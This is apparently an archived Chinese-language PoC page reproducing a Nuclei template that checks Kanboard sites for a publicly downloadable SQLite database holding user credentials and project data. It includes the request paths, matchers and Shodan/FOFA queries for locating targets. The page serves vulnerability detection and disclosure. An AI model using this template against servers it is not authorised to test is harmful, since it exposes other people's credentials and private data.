---
title: 'kanboard-database-exposure: Kanboard - SQLite Database Exposure'
cve: ''
severity: 高危
type: ''
vendor: kanboard
product: kanboard
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/kanboard-database-exposure.yaml
biupoc_url: https://poc.biu.life/ti/zTSYT5_m6493X4uKJU2PKudg8UjyVpVIAmJnvp1jEGpREVjzms8dpa_iFYnXCcPm-TRHTi3nsN0LlzYqgZL9_PL-fMkozouw
references:
- https://pentest-tools.com/vulnerabilities-exploits/kanboard-sqlite-database-exposure_28656
- https://github.com/kanboard/kanboard/security/advisories/GHSA-78pf-vg56-5p8v
- https://nvd.nist.gov/vuln/detail/CVE-2024-51747
- https://docs.kanboard.org/v1/admin/sqlite/
- https://github.security.telekom.com/2025/06/multiple-vulnerabilities-in-kanboard.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
---

# kanboard-database-exposure: Kanboard - SQLite Database Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zTSYT5_m6493X4uKJU2PKudg8UjyVpVIAmJnvp1jEGpREVjzms8dpa_iFYnXCcPm-TRHTi3nsN0LlzYqgZL9_PL-fMkozouw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：kanboard
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detected Kanboard SQLite database file was found to be exposed, containing sensitive information including user credentials, project data, tasks, and comments.

## PoC

```yaml
id: kanboard-database-exposure

info:
  name: Kanboard - SQLite Database Exposure
  author: 0x_Akoko
  severity: high
  description: |
    Detected Kanboard SQLite database file was found to be exposed, containing sensitive information including user credentials, project data, tasks, and comments.
  reference:
    - https://docs.kanboard.org/v1/admin/sqlite/
    - https://kanboard.org/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
  metadata:
    verified: true
    max-request: 2
    shodan-query: http.title:"Kanboard"
    fofa-query: title="Kanboard"
  tags: kanboard,exposure,database,sqlite,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/data/db.sqlite"
      - "{{BaseURL}}/kanboard/data/db.sqlite"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "SQLite format 3", "CREATE TABLE", "INTEGER PRIMARY KEY")'
        condition: and
# digest: 4b0a004830460221008d8384beb1bae519180fd3e054545e1b512edfeb9c360de87cd435304496fb41022100a5dd8867f5fff6657013fe29fcb0488cc38dd7b10a122cf301c474a2c83d8061:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_kanboard-database-exposure-kanboard-sqlite-database-exposure.yaml`](../../pocs/2026/2026_kanboard-database-exposure-kanboard-sqlite-database-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/kanboard-database-exposure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/kanboard-sqlite-database-exposure_28656
- https://github.com/kanboard/kanboard/security/advisories/GHSA-78pf-vg56-5p8v
- https://nvd.nist.gov/vuln/detail/CVE-2024-51747
- https://docs.kanboard.org/v1/admin/sqlite/
- https://github.security.telekom.com/2025/06/multiple-vulnerabilities-in-kanboard.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
